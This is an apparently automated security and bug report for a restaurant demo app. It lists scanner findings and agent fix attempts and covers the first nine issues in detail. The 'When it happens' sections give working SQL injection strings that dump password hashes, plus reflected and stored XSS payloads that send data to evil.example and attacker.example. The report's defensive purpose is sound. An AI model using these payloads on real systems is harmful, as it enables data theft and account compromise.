# Bugs in main

- **Repository:** Adithya-Sr/restaurant-demo
- **Last scan:** 2026-12-21T10:42:24.275Z
- **Report written:** 2026-12-21T12:07:17.945Z

## Summary

39 problems found: vulnerability 14, bug 21, flaky test 2, code smell 2.

| # | Type | Severity | Problem | Where | Status |
|---|---|---|---|---|---|
| 1 | Vulnerability | BLOCKER | Unauthenticated SQL injection through the `sort` parameter on GET /api/restaurants | `backend/src/routes/restaurants.ts:70` | Fixed in PR #19, waiting for the quality gate |
| 2 | Vulnerability | BLOCKER | SQL injection through the `city` filter on GET /api/addresses | `backend/src/routes/customer.ts:35` | Fixed on a branch, waiting for the quality gate |
| 3 | Vulnerability | CRITICAL | Use full commit SHA hash for this dependency. | `.github/workflows/sonar.yml:40` | The fix failed |
| 4 | Vulnerability | CRITICAL | Make sure this weak hash algorithm is not used in a sensitive context here. | `backend/src/auth.ts:47` | Fixed in PR #6, waiting for the quality gate |
| 5 | Vulnerability | CRITICAL | Fix this regular expression that is vulnerable to exponential backtracking, as it can lead to denial of service. | `backend/src/validation.ts:34` | Fixed in PR #10, waiting for the quality gate |
| 6 | Vulnerability | CRITICAL | Reflected XSS in the restaurant search snippet | `backend/src/routes/restaurants.ts:86` | Fixed in PR #18, waiting for the quality gate |
| 7 | Vulnerability | CRITICAL | Stored XSS: review comments are rendered as raw HTML on the restaurant page | `frontend/src/app/restaurants/[id]/page.tsx:214` | Waiting for another fix |
| 8 | Vulnerability | MAJOR | Omitting "--ignore-scripts" allows lifecycle scripts to run during package installation. | `.github/workflows/sonar.yml:25` | Fixed on a branch, waiting for the quality gate |
| 9 | Vulnerability | MAJOR | Make sure that enabling CORS is safe here. | `backend/src/app.ts:21` | The fix failed |
| 10 | Vulnerability | MAJOR | Review this potentially hard-coded password. | `backend/src/seed/seed.ts:7` | The fix failed |
| 11 | Vulnerability | MAJOR | API listens on all network interfaces by default | `backend/src/config.ts:29` | The fix failed |
| 12 | Vulnerability | MAJOR | Open redirect through `next` on the restaurant share link | `backend/src/routes/restaurants.ts:97` | Fixed in PR #21, waiting for the quality gate |
| 13 | Vulnerability | MAJOR | Redis is published on all network interfaces with no password | `docker-compose.yml:5` | Fixed in PR #23, waiting for the quality gate |
| 14 | Vulnerability | MAJOR | Open redirect after sign-in: `destination()` can return a `//evil.com` path | `frontend/src/lib/session.tsx:42` | Fixed in PR #25, waiting for the quality gate |
| 15 | Bug | CRITICAL | Provide a compare function that depends on "String.localeCompare", to reliably sort elements alphabetically. | `backend/src/routes/restaurants.ts:38` | The fix failed |
| 16 | Bug | MAJOR | Consider using 'await' for the promise inside this 'try' or replace it with 'Promise.prototype.catch(...)' usage. | `backend/src/routes/restaurants.ts:41` | Fixed in PR #7, waiting for the quality gate |
| 17 | Bug | MAJOR | Promises must be awaited, end with a call to .catch, end with a call to .then with a rejection handler or be explicitly marked as ignored with the `void` operator. | `backend/src/routes/restaurants.ts:42` | Fixed in PR #8, waiting for the quality gate |
| 18 | Bug | MAJOR | Remove this conditional structure or edit its code blocks so that they're not all the same. | `backend/src/services/orders.ts:185` | Fixed in PR #9, waiting for the quality gate |
| 19 | Bug | MAJOR | Add an explicit "type" attribute to this button. | `frontend/src/app/checkout/page.tsx:214` | Fixed in PR #11, waiting for the quality gate |
| 20 | Bug | MAJOR | Add an explicit "type" attribute to this button. | `frontend/src/app/orders/[id]/page.tsx:186` | The fix failed |
| 21 | Bug | MAJOR | Add an explicit "type" attribute to this button. | `frontend/src/app/owner/menu/page.tsx:176` | Fixed in PR #12, waiting for the quality gate |
| 22 | Bug | MAJOR | Add an explicit "type" attribute to this button. | `frontend/src/app/owner/page.tsx:121` | Fixed in PR #13, waiting for the quality gate |
| 23 | Bug | MAJOR | Add an explicit "type" attribute to this button. | `frontend/src/components/address-form.tsx:50` | The fix failed |
| 24 | Bug | MAJOR | Add an explicit "type" attribute to this button. | `frontend/src/components/auth-form.tsx:56` | Fixed in PR #14, waiting for the quality gate |
| 25 | Bug | MAJOR | Add an explicit "type" attribute to this button. | `frontend/src/components/discover.tsx:69` | The fix failed |
| 26 | Bug | MAJOR | Percentage coupons are rounded to whole rupees instead of paise | `backend/src/services/pricing.ts:29` | Being fixed |
| 27 | Bug | MAJOR | Coupon test uses random quantities and fails about half the time | `backend/test/pricing.test.ts:13` | Waiting for another fix |
| 28 | Bug | MAJOR | Any failure of `/auth/me` is treated as being signed out | `frontend/src/lib/session.tsx:27` | Fixed in PR #24, waiting for the quality gate |
| 29 | Bug | MAJOR | Polling discards every response when requests take longer than 4 seconds | `frontend/src/lib/api.ts:85` | Waiting for another fix |
| 30 | Bug | MAJOR | The SonarQube scan step is commented out, so the workflow never analyses any code | `.github/workflows/sonar.yml:38` | New, not triaged yet |
| 31 | Bug | MINOR | Delivery test is flaky because it allows only 5 ms of real-time delay | `backend/test/delivery.test.ts:23` | Fixed in PR #20, waiting for the quality gate |
| 32 | Bug | MINOR | Checkout reuses one idempotency key after the cart changes, so an edited order is silently dropped | `frontend/src/app/checkout/page.tsx:71` | Waiting for another fix |
| 33 | Bug | MINOR | Delete dialog shows the error from a previous, different address | `frontend/src/app/account/page.tsx:64` | Fixed in PR #22, waiting for the quality gate |
| 34 | Bug | MINOR | A slow "Order again" can overwrite a newer cart without asking | `frontend/src/components/reorder-button.tsx:29` | Fixed in PR #26, waiting for the quality gate |
| 35 | Bug | MINOR | Search, filters and paging do nothing in browsers without `URLSearchParams.size` | `frontend/src/components/discover.tsx:35` | Fixed in PR #27, waiting for the quality gate |
| 36 | Flaky test | not rated | "an order leaves for delivery as soon as pickup is due" passes on some runs and fails on others | `backend/test/delivery.test.ts` | The fix failed |
| 37 | Flaky test | not rated | "a percentage coupon takes the exact share off any cart" passes on some runs and fails on others | `backend/test/pricing.test.ts` | Fixed in PR #17, waiting for the quality gate |
| 38 | Code smell | MAJOR | A form label must have accessible text. | `frontend/src/app/checkout/page.tsx:170` | Fixed in PR #15, waiting for the quality gate |
| 39 | Code smell | MAJOR | A form label must have accessible text. | `frontend/src/app/checkout/page.tsx:197` | Fixed in PR #16, waiting for the quality gate |

## Details

### 1. Unauthenticated SQL injection through the `sort` parameter on GET /api/restaurants

- **Status:** Fixed in PR #19, waiting for the quality gate
- **Type:** Vulnerability
- **Severity:** BLOCKER
- **Where:** `backend/src/routes/restaurants.ts:70`
- **Found by:** Tirion
- **Finding:** `code-bug-45606048fc87`

```ts
     67 |     }
     68 |     // Named sorts first; any other restaurant column can be used directly, such as delivery_fee.
     69 |     const sort = String(req.query.sort || 'relevance');
>    70 |     const orderBy = sort in SORTS ? SORTS[sort as keyof typeof SORTS] : `r.${sort}, r.id`;
     71 |     const clause = where.join(' AND ');
     72 |     const total = db.get<{ n: number }>(`SELECT COUNT(*) AS n FROM restaurants r WHERE ${clause}`, ...params)?.n ?? 0;
     73 |     const rows = db.all<RestaurantRow>(
```

#### What's wrong

If `sort` is not one of the named sorts, the raw query value is inserted into the `ORDER BY` clause:

```ts
const sort = String(req.query.sort || 'relevance');
const orderBy = sort in SORTS ? SORTS[sort] : `r.${sort}, r.id`;
```

`sort` is not part of the validated `restaurantQuery` schema, so any text gets through. `ORDER BY` accepts full expressions, including subqueries on other tables.

The `in` check also matches names inherited from `Object.prototype`, such as `toString`. Those put a function's source text into the SQL.

#### When it happens

A signed-out visitor sends (URL-encoded):

`/api/restaurants?sort=id * (CASE WHEN (SELECT substr(password_hash,1,1) FROM users WHERE id=1)='a' THEN 1 ELSE -1 END)`

The order of the returned restaurants shows whether the guess was right. Repeating this recovers any value in the database one character at a time.

A harmless unknown value, such as `sort=foo` or `sort=toString`, makes the SQL invalid and returns a 500 error.

#### Why it matters

Anyone who can reach the API can extract any data from the database without an account, including emails, password hashes and addresses. Mistyped sort names also cause server errors instead of a 400.

#### How to fix it

Accept only a fixed list of sorts and reject everything else. Add any extra columns to the list explicitly:

```ts
const SORTS = { /* existing entries */ delivery_fee: 'r.delivery_fee, r.id' };
// in restaurantQuery
sort: z.enum(['relevance', 'rating', 'delivery_time', 'cost_low', 'cost_high', 'delivery_fee']).default('relevance')
// in the route
const orderBy = SORTS[query.sort];
```

### 2. SQL injection through the `city` filter on GET /api/addresses

- **Status:** Fixed on a branch, waiting for the quality gate
- **Type:** Vulnerability
- **Severity:** BLOCKER
- **Where:** `backend/src/routes/customer.ts:35`
- **Found by:** Tirion
- **Finding:** `code-bug-4d96ff853ec8`

```ts
     32 | 
     33 |   router.get('/addresses', (req, res) => {
     34 |     const { city } = req.query;
>    35 |     const cityFilter = city ? ` AND city = '${city}'` : '';
     36 |     res.json({ items: db.all(`SELECT ${ADDRESS_COLUMNS} FROM addresses WHERE user_id = ${userId(req)}${cityFilter} ORDER BY id`) });
     37 |   });
     38 | 
```

#### What's wrong

The handler takes `city` straight from the query string and pastes it into the SQL text:

```ts
const cityFilter = city ? ` AND city = '${city}'` : '';
db.all(`SELECT ... FROM addresses WHERE user_id = ${userId(req)}${cityFilter} ORDER BY id`)
```

The value is neither validated against the list of cities nor passed as a bound parameter. A single quote in it ends the string literal, and everything after that runs as SQL. The query returns its rows directly in the JSON response, so an attacker can read other tables with a `UNION`.

#### When it happens

Anyone registers a free customer account and requests (URL-encoded):

`/api/addresses?city=x' UNION SELECT id, email, password_hash, name, phone, role, '' FROM users --`

The injected `SELECT` has the same seven columns as the original, and `--` comments out the rest. The response lists every user's email, phone number and password hash. A value with a single stray quote, such as `O'Brien`, causes a 500 error.

#### Why it matters

Any registered customer can read the whole database, including all users' personal data, password hashes, addresses and orders. The `user_id` restriction is bypassed completely.

#### How to fix it

Validate the value and bind it as a parameter:

```ts
const { city } = z.object({ city: z.enum(CITIES).optional() }).parse(req.query);
const items = city
  ? db.all(`SELECT ${ADDRESS_COLUMNS} FROM addresses WHERE user_id = ? AND city = ? ORDER BY id`, userId(req), city)
  : db.all(`SELECT ${ADDRESS_COLUMNS} FROM addresses WHERE user_id = ? ORDER BY id`, userId(req));
```

### 3. Use full commit SHA hash for this dependency.

- **Status:** The fix failed: Tirion finished without changing any files. It said: I couldn't make this fix because I can't resolve the commit SHA for the pinned action. Nothing in the repo has been changed. **What the finding is:** `.github/workflows/sonar.yml` line 40 is a commented-out `uses: SonarSource/sonarqube-scan-action@v9`. The scan step is disabled, so the reference is inert, but the scanner still flags it. The fix is to pin it to a full commit SHA. **Why I stopped:** Resolving the `v9` tag to a SHA needs `git ls-remote` against github.com. That call was denied by the headless network policy (`capability=network`). I did not retry it or work around the denial. I also did not guess a SHA, because a wrong hash would be worse than the current tag. **To finish, either:** 1. Allow network access to `github.com` for this run, then I can resolve the SHA and update line 40 to `uses: SonarSource/sonarqube-scan-action@<sha> # v9`. 2. Give me the full commit SHA for `SonarSource/sonarqube-scan-action` `v9`, and I'll apply it. **Other notes:** - The workflow's active steps use `actions/checkout@v7` and `actions/setup-node@v7`. The finding only names line 40, so I left them alone. - No test covers a workflow comment. The change would be verified by the scanner rerunning on the branch, not by the project's test suite.
- **Type:** Vulnerability
- **Severity:** CRITICAL
- **Where:** `.github/workflows/sonar.yml:40`
- **Found by:** SonarQube Cloud, rule `githubactions:S7637`
- **Finding:** `cve-980548188e73`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RQOuEQoGrBCTx6C

```yml
     37 |       # A failed test still fails the job, but the code is analysed either way.
     38 |       #- name: Scan
     39 |       #  if: ${{ !cancelled() && steps.install.outcome == 'success' }}
>    40 |       #  uses: SonarSource/sonarqube-scan-action@v9
     41 |       #  env:
     42 |       #   SONAR_TOKEN: ${{ secrets.SONAR_TOKEN }}
     43 | 
```

#### What's wrong

Use full commit SHA hash for this dependency.

#### The rule it breaks

External GitHub Actions and workflows should be pinned to a commit hash

#### How to fix it

For actions used in steps, the recommended fix is a workflow lockfile, described in the Workflow lockfile section below, which also covers
transitive dependencies and keeps your workflow files readable. The lockfile does not cover reusable workflows or Docker images. For reusable
workflows, or if you do not use a lockfile, replace the branch or tag after `@` with a full commit SHA from the upstream repository. Keep a
version comment so reviewers can recognize the intended release. For Docker images, use an image digest as described in the Docker references
section.

These snippets show a single workflow step from a third-party action. The SHA below identifies the `docker/setup-buildx-action` v3.11.1
release; it illustrates pinning rather than recommending a current version.

**Noncompliant code example**

```
- uses: docker/setup-buildx-action@v3.11.1 # Noncompliant: tags can move
```

**Compliant solution**

```
- uses: docker/setup-buildx-action@e468171a9de216ec08956ac3ada2f0791b6bd435 # v3.11.1
```

**Select and maintain the revision**

Verify that the SHA belongs to the intended upstream repository and corresponds to the release or reviewed commit. Use the full SHA, not a
shortened hash. For reusable workflows, keep the workflow path and pin its reference in the same way:
`owner/repo/.github/workflows/build.yml@<full-commit-sha>`.

A pin fixes the referenced revision; it does not establish that the code is safe or pin everything that code downloads. Review dependency behavior
and permissions, and update pins through reviewed changes when fixes or new releases are available. Dependency update tools can help keep the SHA and
version comment aligned.

**Workflow lockfile**

The recommended way to pin actions used in steps is a workflow lockfile, `.github/workflows/actions.lock`, which you generate with `gh actions-lock`. It lets you keep readable tags in your workflows. The lockfile
records the exact commit of each action, including indirect dependencies, and GitHub rejects the run if that commit is no longer reachable from the
recorded tag or branch.

The rule does not report a step-level `uses` reference when the lockfile locks it for that workflow. The lockfile only covers the
workflows you add to it, so add each workflow explicitly.

```
# .github/workflows/ci.yml
jobs:
  build:
    steps:
      - uses: octo-org/deploy-action@v3.1.0 # Compliant: locked in actions.lock
```

```
# .github/workflows/actions.lock
version: 'v0.0.3'
workflows:
    '.github/workflows/ci.yml':
        - 'octo-org/deploy-action@v3.1.0'
dependencies:
    'octo-org/deploy-action@v3.1.0':
        ref: 'v3.1.0'
        commit: 'sha1-<full commit SHA>'
```

The lockfile does not cover calls to reusable workflows, written as `jobs.<job_id>.uses`, or Docker images referenced with
`docker://`, so you still need to pin them as described above.

**Trust-policy exceptions**

By default, the rule does not report actions and reusable workflows from the analyzed repository’s own GitHub organization. Set the
`trustSameOrganization` parameter to `false` to disable that exception.

You can use the `trustedPrefixes` parameter to configure which reference prefixes (for example, another organization you own) are
trusted for GitHub Actions. Each prefix should end with `/` (e.g. `my-org/`) so that organizations sharing the same prefix are
not unintentionally trusted.

The default value for `trustedPrefixes` is `./,$/,actions/,github/`. Trusted references are not reported even when they use a
tag or branch that can move.

**Docker references**

Docker images are identified by image digests rather than Git commit SHAs. Use an immutable image digest for a reviewed image. The
`trustedDockerPrefixes` parameter configures Docker-specific trust exceptions; add your organization’s image prefix there only if that
exception matches your policy. Same-organization trust does not apply to Docker images.

#### Why it matters

A branch or tag used to reference an external action or reusable workflow can be moved to different code without a change to your workflow. A
compromised dependency can then read available secrets or modify build artifacts. Pin the reference to the full commit SHA of a revision you have
reviewed.

### 4. Make sure this weak hash algorithm is not used in a sensitive context here.

- **Status:** Fixed in PR #6, waiting for the quality gate
- **Type:** Vulnerability
- **Severity:** CRITICAL
- **Where:** `backend/src/auth.ts:47`
- **Found by:** SonarQube Cloud, rule `typescript:S4790`
- **Finding:** `cve-4dd133562c55`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RQAuEQoGrBCTx52

```ts
     44 |   return actual.toString('hex') === hash;
     45 | }
     46 | 
>    47 | const hashToken = (token: string) => createHash('sha1').update(token).digest('hex');
     48 | 
     49 | function readToken(req: Request): string | undefined {
     50 |   for (const part of (req.headers.cookie ?? '').split(';')) {
```

#### What's wrong

Make sure this weak hash algorithm is not used in a sensitive context here.

#### The rule it breaks

Weak hashing algorithms should not be used

#### Why it matters

Cryptographic hash algorithms such as MD2, MD4, MD5, MD6, HAVAL-128, DSA (which uses SHA-1), RIPEMD, RIPEMD-128, RIPEMD-160, and SHA-1 are no
longer considered secure, because it is computationally feasible to find two different inputs that produce the same hash output — a collision. Message
authentication code (MAC) algorithms such as HMAC-MD5 or HMAC-SHA1 use these weak hash functions as building blocks and are likewise considered legacy
algorithms. When a weak hashing algorithm is used to protect sensitive data — such as storing passwords, generating security tokens, or verifying data
integrity — its weakness can be exploited to defeat that protection.

**What is the potential impact?**

**Breach of confidentiality**

When weak hashing is used for password storage or security tokens, an attacker who obtains the hashed values can recover the original data more
easily through brute force or precomputed (rainbow table) attacks.

**Data integrity compromise**

When weak hashing is used to verify the integrity of data or downloaded files, an attacker can craft a different input that produces the same hash,
allowing them to substitute malicious content without detection.

#### How to fix it

To hash passwords or other sensitive data, use a slow, memory-hard algorithm specifically designed for that purpose. In order of preference:
`Argon2`, `scrypt`, `bcrypt`, or `PBKDF2`. These algorithms make brute-force and rainbow-table attacks
computationally expensive.

For non-sensitive use cases such as data integrity or fingerprinting, use a modern cryptographic hash function such as `SHA-256`,
`SHA-512`, or `SHA-3`.

The following noncompliant example uses a weak hashing algorithm that is vulnerable to collision and preimage attacks.

**Noncompliant code example**

```
const crypto = require("crypto");

const hash = crypto.createHash('sha1'); // Noncompliant
```

**Compliant solution**

```
const crypto = require("crypto");

const hash = crypto.createHash('sha512');
```

#### About this rule

Using a weak hashing algorithm to protect sensitive data can compromise the security guarantees the hash is meant to provide.

### 5. Fix this regular expression that is vulnerable to exponential backtracking, as it can lead to denial of service.

- **Status:** Fixed in PR #10, waiting for the quality gate
- **Type:** Vulnerability
- **Severity:** CRITICAL
- **Where:** `backend/src/validation.ts:34`
- **Found by:** SonarQube Cloud, rule `typescript:S5852`
- **Finding:** `cve-bace4e752fe4`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6ROkuEQoGrBCTx5w

```ts
     31 | 
     32 | export const addressBody = z.object({
     33 |   label: text('Label', 30),
>    34 |   line1: text('Address', 150).regex(/^([^<>]+\s*)+$/, 'Address cannot contain < or >'),
     35 |   line2: optionalText('Landmark', 150),
     36 |   city,
     37 |   pincode: z.string({ error: 'PIN code is required' }).trim().regex(/^[1-9]\d{5}$/, 'Enter a 6-digit PIN code'),
```

#### What's wrong

Fix this regular expression that is vulnerable to exponential backtracking, as it can lead to denial of service.

#### The rule it breaks

Regular expressions should not cause catastrophic backtracking

#### Why it matters

Regular expression engines use backtracking to try all possible execution paths when evaluating a pattern against an input. In some cases, this
leads to catastrophic backtracking situations where the worst-case evaluation time grows exponentially with the input size. A small, carefully crafted
input (around 20 characters) can trigger exponential backtracking and cause a denial of service of the application.

This rule reports regular expressions that create exponential backtracking.

**What is the potential impact?**

**Denial of service**

An attacker who can control the input matched against a vulnerable regular expression can craft a payload that causes the regex engine to explore
an exponential number of execution paths. This causes the matching thread to consume excessive CPU time, preventing the application from serving
legitimate users.

#### How to fix it

To fix a vulnerable regular expression, consider the following strategies:

- Replace `.` with negated character classes to exclude separators where applicable (e.g., `[^_]*` instead of
`.*` before `_`).
- Use bounded quantifiers such as `{1,5}` to limit repetitions.
- Restructure nested quantifiers so the inner group can match in only one way.
- JavaScript does not support possessive quantifiers, but atomic grouping can be emulated using lookahead assertions and backreferences.
- Use a non-backtracking implementation such as node-re2.

The following regular expression is vulnerable to exponential backtracking and will never terminate for the given input.

**Noncompliant code example**

```
/(a+)+$/.test(
"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"+
"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"+
"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"+
"aaaaaaaaaaaaaaa!"
); // Noncompliant
```

**Compliant solution**

Atomic grouping can be emulated using lookahead assertions and backreferences:

```
/((?=(a+))\2)+$/.test(
"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"+
"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"+
"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"+
"aaaaaaaaaaaaaaa!"
);
```

#### About this rule

Regular expression engines rely on backtracking to evaluate patterns against input. Certain regex patterns lead to catastrophic backtracking, where
the evaluation time grows exponentially with the input size.

### 6. Reflected XSS in the restaurant search snippet

- **Status:** Fixed in PR #18, waiting for the quality gate
- **Type:** Vulnerability
- **Severity:** CRITICAL
- **Where:** `backend/src/routes/restaurants.ts:86`
- **Found by:** Tirion
- **Finding:** `code-bug-43dc96373372`

```ts
     83 |     const rows = db.all<{ id: number; name: string }>(`SELECT id, name FROM restaurants WHERE name LIKE ? ESCAPE '\\' ORDER BY name`, likePattern(term));
     84 |     res.type('html');
     85 |     if (!rows.length) {
>    86 |       res.send(`<p>No restaurants match <strong>${term}</strong></p>`);
     87 |       return;
     88 |     }
     89 |     res.send(`<ul>${rows.map((row) => `<li><a href="/restaurants/${row.id}">${row.name}</a></li>`).join('')}</ul>`);
```

#### What's wrong

`GET /api/restaurants/snippet` responds with `Content-Type: text/html`. When nothing matches, it puts the raw search term into the page:

```ts
res.send(`<p>No restaurants match <strong>${term}</strong></p>`);
```

`term` comes from the query string and is never HTML-escaped, so markup in it becomes live HTML. The frontend forwards `/api/*` to this server, so the script runs on the same origin as the app. The success branch also inserts `row.name` without escaping.

#### When it happens

A signed-in user opens a link such as:

`http://localhost:3000/api/restaurants/snippet?search=<script>fetch('/api/addresses').then(r=>r.text()).then(t=>fetch('https://evil.example/?d='+encodeURIComponent(t)))</script>`

No restaurant matches, so the script is returned in the page and runs with the victim's session.

#### Why it matters

An attacker who gets a user to click a link can act as that user. They can read addresses and orders, place or cancel orders, or change an owner's menu and order statuses. The `HttpOnly` cookie does not help, because the script makes its requests from the app's own origin.

#### How to fix it

Escape all values before putting them in the HTML:

```ts
const escapeHtml = (s: string) =>
  s.replace(/[&<>"']/g, (c) => `&#${c.charCodeAt(0)};`);

res.send(`<p>No restaurants match <strong>${escapeHtml(term)}</strong></p>`);
```

Do the same for `row.name`. A restrictive `Content-Security-Policy` header on this response adds further protection.

### 7. Stored XSS: review comments are rendered as raw HTML on the restaurant page

- **Status:** Waiting for another fix
- **Type:** Vulnerability
- **Severity:** CRITICAL
- **Where:** `frontend/src/app/restaurants/[id]/page.tsx:214`
- **Found by:** Tirion
- **Finding:** `code-bug-a6687bb65b85`

```tsx
    211 |               <Rating value={review.rating} />
    212 |               <span className="text-muted">{date(review.createdAt)}</span>
    213 |             </p>
>   214 |             {review.comment && <p className="mt-1 break-words" dangerouslySetInnerHTML={{ __html: review.comment.replaceAll('\n', '<br />') }} />}
    215 |           </li>
    216 |         ))}
    217 |       </ul>
```

#### What's wrong

The `Reviews` component shows each comment with `dangerouslySetInnerHTML={{ __html: review.comment.replaceAll('\n', '<br />') }}`.

1. The comment is free text written by a customer through `POST /api/orders/:id/review`.
2. The backend's `reviewBody` schema only trims it and limits it to 500 characters. It does not escape or reject HTML.
3. `GET /api/restaurants/:id/reviews` returns the comment unchanged.
4. This page inserts it into the DOM as HTML. Only newlines are changed, so any markup in the comment becomes live.

React's normal text escaping is bypassed. The order page shows the same comment safely with `{order.review.comment}`.

#### When it happens

A customer with a delivered order posts a review with the comment `<img src=x onerror="fetch('/api/orders').then(r=>r.text()).then(t=>fetch('https://attacker.example/',{method:'POST',body:t}))">`. Everyone who then opens that restaurant's page, signed in or not, runs the script when the review list loads.

#### Why it matters

Any customer who can review an order can run JavaScript in the browsers of all visitors to that restaurant page, including its owner, whose dashboard links to it. The session cookie is `httpOnly`, so it can't be read directly. The script can still call the same-origin API as the victim: read names, phone numbers, addresses and orders, place or cancel orders, or change an owner's menu and prices. The payload is stored, so it keeps running until the review is removed.

#### How to fix it

Render the comment as text and let CSS keep the line breaks:

```tsx
{review.comment && <p className="mt-1 break-words whitespace-pre-line">{review.comment}</p>}
```

This needs no HTML, so `dangerouslySetInnerHTML` can be removed.

### 8. Omitting "--ignore-scripts" allows lifecycle scripts to run during package installation.

- **Status:** Fixed on a branch, waiting for the quality gate
- **Type:** Vulnerability
- **Severity:** MAJOR
- **Where:** `.github/workflows/sonar.yml:25`
- **Found by:** SonarQube Cloud, rule `githubactions:S6505`
- **Finding:** `cve-44024396f8d9`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RQOuEQoGrBCTx6B

```yml
     22 | 
     23 |       - name: Install backend
     24 |         id: install
>    25 |         run: npm ci --prefix backend
     26 | 
     27 |       # Run from the repository root so the paths in lcov.info match sonar.sources.
     28 |       - name: Test with coverage
```

#### What's wrong

Omitting "--ignore-scripts" allows lifecycle scripts to run during package installation.

#### The rule it breaks

Unrestricted JavaScript package manager scripts should not be executed during installation

#### How to fix it

Bun blocks lifecycle scripts by default for most packages (opt-in model), but
still executes them for a built-in list of popular npm packages.

**Noncompliant code example**

```
steps:
  - run: bun install  # Noncompliant
```

**Compliant solution**

```
steps:
  - run: bun install --ignore-scripts
```

#### About this rule

When installing dependencies, some package managers will automatically execute scripts distributed along with the source code of packages.
Post-install scripts, for example, are a common way to execute malicious code at install time whenever a package is compromised.

Unrestricted installation scripts can execute code from dependencies that you have not reviewed. Disable these scripts, or restrict execution to
dependencies whose required scripts you have explicitly approved.

#### Why it matters

When package managers execute installation scripts, they run arbitrary code distributed with third-party packages. A compromised package can use
this mechanism to execute malicious code on the build system, potentially stealing credentials, injecting backdoors, or otherwise compromising the
supply chain.

**What is the potential impact?**

If a dependency is compromised and its scripts are executed, an attacker can run arbitrary code with the permissions of the process performing the
installation. This can lead to credential theft from the build environment, introduction of backdoors into the application, or lateral movement within
CI/CD infrastructure.

### 9. Make sure that enabling CORS is safe here.

- **Status:** The fix failed: Tirion exited with code 1: tirion: session sess_742c44653f04b2fe tool: read_slice, backend/src/app.ts tool: grep, (?i)cors\|origin\|localhost\|VITE_\|process\.env\|proxy tool: glob, backend/**/* tool: read_slice, backend/package.json tool: read_slice tool: grep, fetch\(\|API_URL\|:4000 tool: shell, Test-Path node_modules, backend/node_modules; Get-Content package.json tool: apply_patch, backend/src/app.ts tool: shell, npm test tool: shell, npm test, failed: exit 1 tool: shell, npm run typecheck; git diff --stat tool: shell, git ls-files --eol backend/src/app.ts backend/test/helpers.ts backend/test/access.test.ts; git status --short tool: read_slice, backend/src/services/pricing.ts tool: read_slice, backend/test/pricing.test.ts tirion: Waiting for the memory pass to end; ctrl+c stops waiting and closes the session tirion: incomplete after 1m 06s, 13 tool calls, 1 failed, 9 files, claude-opus-5-5, 194,982 input and 3,729 output tokens, $0.33, session sess_742c44653f04b2fe warning: stopped early because the model did not produce a usable result after retrying. Completion recovery stopped: the check still fails after one request, with no file changed since. The check `shell: npm test` still fails, continue it in the session with `tirion --resume sess_742c44653f04b2fe`
- **Type:** Vulnerability
- **Severity:** MAJOR
- **Where:** `backend/src/app.ts:21`
- **Found by:** SonarQube Cloud, rule `typescript:S5122`
- **Finding:** `cve-9b56b9a72dde`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RQBuEQoGrBCTx53

```ts
     18 |   });
     19 |   app.all('/api/{*path}', (req, res, next) => {
     20 |     if (req.headers.origin) {
>    21 |       res.setHeader('Access-Control-Allow-Origin', req.headers.origin);
     22 |       res.setHeader('Access-Control-Allow-Credentials', 'true');
     23 |       res.setHeader('Access-Control-Allow-Methods', 'GET, POST, PUT, PATCH, DELETE');
     24 |       res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
```

#### What's wrong

Make sure that enabling CORS is safe here.

#### How it happens

- `backend/src/app.ts:21`: Sensitive configuration

#### The rule it breaks

Cross-Origin Resource Sharing (CORS) policy should be restricted to trusted origins

#### About this rule

Setting an overly permissive Cross-Origin Resource Sharing (CORS) policy allows malicious websites to read responses from your application on
behalf of authenticated users.

#### Why it matters

Same-origin policy in browsers prevents JavaScript from
making cross-origin HTTP requests to resources with a different origin (domain, protocol, or port). The Cross-Origin Resource Sharing (CORS) mechanism allows servers to relax this
restriction by including `Access-Control-Allow-Origin` response headers that tell browsers which origins are permitted.

Setting the `Access-Control-Allow-Origin` header to a wildcard (`*`) or dynamically reflecting a user-supplied
`Origin` header without validation completely disables same-origin protection for the affected resource.

**What is the potential impact?**

**Sensitive data exposure**

When CORS restrictions are disabled, a malicious website visited by an authenticated user can issue cross-origin requests to the vulnerable
application and read the responses. This allows attackers to steal sensitive data accessible to the victim, such as account details, API keys, or
private application data.

**Account takeover**

If the application is also configured with `Access-Control-Allow-Credentials: true`, the browser will include cookies and HTTP
authentication headers in cross-origin requests. Attackers can then perform authenticated operations on behalf of the victim, potentially leading to
full account takeover or unauthorized data modification.

#### How to fix it

Set the `Access-Control-Allow-Origin` header to a specific trusted origin, and validate user-supplied origins against an allow-list.

**Noncompliant code example**

```
const http = require('http');
const srv = http.createServer((req, res) => {
  res.writeHead(200, { 'Access-Control-Allow-Origin': '*' }); // Noncompliant
  res.end('ok');
});
srv.listen(3000);
```

User-controlled origin:

```
function (req, res) {
  const origin = req.headers.origin;
  res.setHeader('Access-Control-Allow-Origin', origin); // Noncompliant
};
```

**Compliant solution**

```
const http = require('http');
const srv = http.createServer((req, res) => {
  res.writeHead(200, { 'Access-Control-Allow-Origin': 'trustedwebsite.com' });
  res.end('ok');
});
srv.listen(3000);
```

User-controlled origin validated with an allow-list:

```
function (req, res) {
  const origin = req.headers.origin;

  if (origin === 'https://trustedwebsite.com') {
    res.setHeader('Access-Control-Allow-Origin', origin);
  }
};
```

### 10. Review this potentially hard-coded password.

